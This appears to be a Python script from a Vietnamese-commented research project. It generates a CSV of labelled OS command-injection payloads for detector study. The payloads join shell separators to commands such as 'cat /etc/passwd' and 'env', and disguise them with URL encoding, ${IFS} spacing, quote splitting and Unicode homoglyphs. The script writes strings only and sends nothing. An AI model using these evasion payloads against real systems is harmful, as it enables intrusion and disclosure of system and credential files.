"""Sinh tap payload ne tranh cho Tuan 5 (RQ3). KHONG gui di dau — chi tao chuoi ra CSV."""
import urllib.parse
from pathlib import Path

import pandas as pd

ROOT = Path(__file__).resolve().parents[2]
OUT = ROOT / "data/evasion/evasion_candidates.csv"

BASE_CMDS = ["id", "whoami", "uname -a", "cat /etc/passwd", "ls -la /", "echo T05MARKER",
             "sleep 3", "pwd", "hostname", "env"]
SEPARATORS = [";", "|", "&&", "||", "\n", "&"]

HOMO = {"a": "а", "e": "е", "o": "о", "i": "і", "c": "с"}

def enc(cmd, sep):
    return urllib.parse.quote(sep) + cmd

def ifs(cmd, sep):
    return sep + cmd.replace(" ", "${IFS}")

def env_var_quote(cmd, sep):

    head = cmd.split(" ")[0]
    quoted = head[0] + "''" + head[1:] if len(head) > 1 else head
    return sep + cmd.replace(head, quoted, 1)

def unicode_lookalike(cmd, sep):
    return sep + "".join(HOMO.get(ch, ch) for ch in cmd)

def comment(cmd, sep):
    return sep + cmd + " #" + "A" * 3

TECHNIQUES = {"encode": enc, "ifs": ifs, "env_var_quote": env_var_quote,
              "unicode_lookalike": unicode_lookalike, "comment": comment}

def main():
    rows, i = [], 1
    for tech, fn in TECHNIQUES.items():
        for cmd in BASE_CMDS:
            for sep in SEPARATORS:
                rows.append({"payload_id": f"ev_{i:04d}", "technique": tech, "base_cmd": cmd,
                             "separator": sep, "payload": fn(cmd, sep), "label": 1, "executed": ""})
                i += 1
    df = pd.DataFrame(rows).drop_duplicates(subset=["payload"]).reset_index(drop=True)
    OUT.parent.mkdir(parents=True, exist_ok=True)
    df.to_csv(OUT, index=False, encoding="utf-8")
    print(f"Sinh {len(df)} payload ne tranh ({df.technique.nunique()} ky thuat) -> {OUT}")
    print(df.technique.value_counts().to_string())

if __name__ == "__main__":
    main()
